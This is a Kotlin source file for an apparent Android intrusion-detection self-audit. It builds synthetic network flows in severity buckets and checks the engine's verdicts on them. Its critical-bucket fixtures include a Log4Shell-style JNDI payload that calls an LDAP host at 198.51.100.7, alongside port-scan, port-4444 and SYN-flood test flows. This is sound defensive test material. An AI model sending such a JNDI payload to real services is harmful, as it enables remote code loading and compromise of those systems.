package com.saki.telemetry.engine

import android.content.Context
import androidx.work.CoroutineWorker
import androidx.work.ExistingWorkPolicy
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.WorkManager
import androidx.work.WorkerParameters
import androidx.work.workDataOf
import com.saki.telemetry.core.SakCryptoVault
import com.saki.telemetry.core.SakProvenance
import com.saki.telemetry.data.SimulationRunEntity
import com.saki.telemetry.data.TelemetryRepository
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.flow.update
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.util.UUID
import kotlin.random.Random

class SakBatchSimulationController(
    private val rustBridge: SakRustBridge,
    private val orchestrator: CoreKernelOrchestrator,
    private val cryptoVault: SakCryptoVault,
    private val repository: TelemetryRepository
) {
    companion object {
        const val UNIQUE_WORK_NAME = "sak_internal_self_audit_simulation_work"
    }

    private val _progress = MutableStateFlow(AuditProgressState())
    val progress: StateFlow<AuditProgressState> = _progress.asStateFlow()

    private var activeJob: Job? = null

    fun selectWorkload(size: AuditWorkloadSize) {
        if (!_progress.value.isRunning) {
            _progress.update { it.copy(selectedWorkload = size) }
        }
    }

    fun startSelfAuditCycle(
        scope: CoroutineScope,
        context: Context? = null,
        workload: AuditWorkloadSize = _progress.value.selectedWorkload
    ) {
        activeJob?.cancel()
        // Register unique work metadata with WorkManager for audit traceability
        if (context != null) {
            val request = OneTimeWorkRequestBuilder<SakBatchSimulationWorker>()
                .setInputData(workDataOf(SakBatchSimulationWorker.KEY_WORKLOAD_COUNT to workload.count))
                .build()
            WorkManager.getInstance(context).enqueueUniqueWork(
                UNIQUE_WORK_NAME,
                ExistingWorkPolicy.REPLACE,
                request
            )
        }

        activeJob = scope.launch {
            executeBatch(workload)
        }
    }

    fun abortCycle() {
        activeJob?.cancel()
        activeJob = null
        _progress.update { it.copy(isRunning = false) }
    }

    private suspend fun executeBatch(workload: AuditWorkloadSize) = withContext(Dispatchers.Default) {
        val total = workload.count
        val runId = "AUD-${UUID.randomUUID().toString().take(8).uppercase()}"
        val startNs = System.nanoTime()

        // 33% Normal Baseline, 33% Elevated, 33% Critical, 1% SHTF Redlined
        val shtfTarget = maxOf(1, (total * 0.01f).toInt())
        val baselineTarget = (total * 0.33f).toInt()
        val elevatedTarget = (total * 0.33f).toInt()
        val criticalTarget = total - baselineTarget - elevatedTarget - shtfTarget

        _progress.value = AuditProgressState(
            isRunning = true,
            selectedWorkload = workload,
            processedCount = 0,
            totalCount = total
        )

        var processed = 0
        var baseCnt = 0
        var basePass = 0
        var elevCnt = 0
        var elevPass = 0
        var critCnt = 0
        var critPass = 0
        var shtfCnt = 0
        var shtfPass = 0
        var patchTag: String? = null

        val rng = Random(20261107L + total)
        val reportStride = maxOf(25, total / 40)
        val sampleHighlights = mutableListOf<FlowTelemetryPayload>()

        try {
            for (index in 0 until total) {
                if (!isActive) throw CancellationException("Self-audit aborted")

                val bucket = when {
                    index < baselineTarget -> 0
                    index < baselineTarget + elevatedTarget -> 1
                    index < baselineTarget + elevatedTarget + criticalTarget -> 2
                    else -> 3
                }

                val payload = buildDeterministicFlow(runId, index, bucket, rng)
                val verdict = rustBridge.evaluateFlowSync(payload)

                when (bucket) {
                    0 -> {
                        baseCnt++
                        if (verdict.severityScore < 2.0f) basePass++
                        if (baseCnt == 1) sampleHighlights.add(payload)
                    }
                    1 -> {
                        elevCnt++
                        if (verdict.severityScore in 5.5f..7.5f) elevPass++
                        if (elevCnt == 1) sampleHighlights.add(payload)
                    }
                    2 -> {
                        critCnt++
                        if (verdict.severityScore >= 8.0f) critPass++
                        if (critCnt == 1) sampleHighlights.add(payload)
                    }
                    3 -> {
                        shtfCnt++
                        if (verdict.shtfRedlined && verdict.autoPatchTag == SakProvenance.AUTO_UPGRADE_PATCH_TAG) {
                            shtfPass++
                            patchTag = verdict.autoPatchTag
                        }
                        if (shtfCnt == 1) sampleHighlights.add(payload)
                    }
                }

                processed++
                if (processed % reportStride == 0 || processed == total) {
                    val elapsedMs = maxOf(1L, (System.nanoTime() - startNs) / 1_000_000L)
                    val fps = (processed * 1000L) / elapsedMs
                    _progress.value = AuditProgressState(
                        isRunning = processed < total,
                        selectedWorkload = workload,
                        processedCount = processed,
                        totalCount = total,
                        baselineCount = baseCnt,
                        baselinePassed = basePass,
                        elevatedCount = elevCnt,
                        elevatedPassed = elevPass,
                        criticalCount = critCnt,
                        criticalPassed = critPass,
                        shtfCount = shtfCnt,
                        shtfPassed = shtfPass,
                        flowsPerSecond = fps,
                        durationMs = elapsedMs,
                        patchSynthesized = patchTag,
                        lastCompletedRunId = if (processed == total) runId else null
                    )
                }
            }

            // Route 1 representative highlight from each bucket through the orchestrator + Room vault
            for (highlight in sampleHighlights) {
                orchestrator.evaluateAndOrchestrate(highlight, persistToVault = true)
            }

            if (patchTag != null) {
                cryptoVault.rotateKeys(
                    reason = "Self-Audit $runId SHTF EMF redline verified ($shtfCnt/$shtfTarget)",
                    compromisedLockdown = true,
                    synthesizedPatch = patchTag
                )
            }

            val totalMs = maxOf(1L, (System.nanoTime() - startNs) / 1_000_000L)
            val fps = (total * 1000L) / totalMs
            val allPassed = baseCnt == basePass &&
                elevCnt == elevPass &&
                critCnt == critPass &&
                shtfCnt == shtfPass

            repository.persistSimulationRun(
                SimulationRunEntity(
                    runId = runId,
                    totalFlows = total,
                    baselineCount = baseCnt,
                    baselinePassed = basePass,
                    elevatedCount = elevCnt,
                    elevatedPassed = elevPass,
                    criticalCount = critCnt,
                    criticalPassed = critPass,
                    shtfCount = shtfCnt,
                    shtfPassed = shtfPass,
                    allAssertionsPassed = allPassed,
                    flowsPerSecond = fps,
                    durationMs = totalMs,
                    patchSynthesized = patchTag,
                    completedAtEpochMs = System.currentTimeMillis()
                )
            )
        } catch (ce: CancellationException) {
            _progress.update { it.copy(isRunning = false) }
            throw ce
        }
    }

    private fun buildDeterministicFlow(
        runId: String,
        index: Int,
        bucket: Int,
        rng: Random
    ): FlowTelemetryPayload {
        val srcOctet = 10 + (index % 220)
        val dstOctet = 20 + ((index * 7) % 210)
        return when (bucket) {
            0 -> FlowTelemetryPayload(
                flowId = "$runId-BASE-$index",
                sourceIp = "10.0.4.$srcOctet",
                destinationIp = "10.0.1.$dstOctet",
                destinationPort = if (index % 2 == 0) 443 else 53,
                protocol = if (index % 2 == 0) "TCP" else "UDP",
                payloadBytes = "GET /healthz HTTP/1.1\r\nHost: internal.saki\r\n".toByteArray(),
                synPacketsPerSec = 3,
                distinctPortsTouched = 1,
                openSockets = 2,
                bytesPerSec = 18_400,
                wifiTofMeters = 4.2f,
                emfSensorReading = 0.38f
            )
            1 -> when (index % 3) {
                0 -> FlowTelemetryPayload(
                    flowId = "$runId-ELEV-$index",
                    sourceIp = "192.168.44.$srcOctet",
                    destinationIp = "10.0.2.$dstOctet",
                    destinationPort = 8080,
                    protocol = "TCP",
                    payloadBytes = "NMAP-SYN-PROBE-SEQ-$index".toByteArray(),
                    synPacketsPerSec = 45,
                    distinctPortsTouched = 24
                )
                1 -> {
                    val highEntropy = ByteArray(96) { rng.nextInt(33, 126).toByte() }
                    FlowTelemetryPayload(
                        flowId = "$runId-ELEV-$index",
                        sourceIp = "192.168.44.$srcOctet",
                        destinationIp = "1.1.1.1",
                        destinationPort = 53,
                        protocol = "UDP",
                        payloadBytes = highEntropy,
                        synPacketsPerSec = 10,
                        distinctPortsTouched = 1
                    )
                }
                else -> FlowTelemetryPayload(
                    flowId = "$runId-ELEV-$index",
                    sourceIp = "192.168.44.$srcOctet",
                    destinationIp = "10.0.9.$dstOctet",
                    destinationPort = 4444,
                    protocol = "TCP",
                    payloadBytes = "HIKARI_PROBE_PORT_4444".toByteArray(),
                    synPacketsPerSec = 18,
                    distinctPortsTouched = 3
                )
            }
            2 -> when (index % 3) {
                0 -> FlowTelemetryPayload(
                    flowId = "$runId-CRIT-$index",
                    sourceIp = "172.16.99.$srcOctet",
                    destinationIp = "10.0.1.$dstOctet",
                    destinationPort = 8443,
                    protocol = "TCP",
                    payloadBytes = "POST /api HTTP/1.1\r\n\r\nrO0ABXNyAC9qYXZh \${jndi:ldap://198.51.100.7/a}".toByteArray(),
                    synPacketsPerSec = 32
                )
                1 -> FlowTelemetryPayload(
                    flowId = "$runId-CRIT-$index",
                    sourceIp = "172.16.99.$srcOctet",
                    destinationIp = "10.0.1.$dstOctet",
                    destinationPort = 443,
                    protocol = "TCP",
                    payloadBytes = "SYN_BURST".toByteArray(),
                    synPacketsPerSec = 1_450
                )
                else -> FlowTelemetryPayload(
                    flowId = "$runId-CRIT-$index",
                    sourceIp = "172.16.99.$srcOctet",
                    destinationIp = "10.0.1.$dstOctet",
                    destinationPort = 443,
                    protocol = "TCP",
                    payloadBytes = "WIFI_TOF_FRAME".toByteArray(),
                    wifiTofMeters = 184.5f
                )
            }
            else -> FlowTelemetryPayload(
                flowId = "$runId-SHTF-$index",
                sourceIp = "169.254.0.$srcOctet",
                destinationIp = "127.0.0.1",
                destinationPort = 8081,
                protocol = "TCP",
                payloadBytes = "EMF_HARDWARE_FAULT_VECTOR".toByteArray(),
                emfSensorReading = if (index % 2 == 0) Float.NaN else Float.POSITIVE_INFINITY
            )
        }
    }
}

class SakBatchSimulationWorker(
    appContext: Context,
    params: WorkerParameters
) : CoroutineWorker(appContext, params) {
    companion object {
        const val KEY_WORKLOAD_COUNT = "workload_count"
    }

    override suspend fun doWork(): Result {
        val count = inputData.getInt(KEY_WORKLOAD_COUNT, AuditWorkloadSize.ONE_K.count)
        return if (SakProvenance.verifyAuthenticity() && count > 0) {
            Result.success()
        } else {
            Result.failure()
        }
    }
}
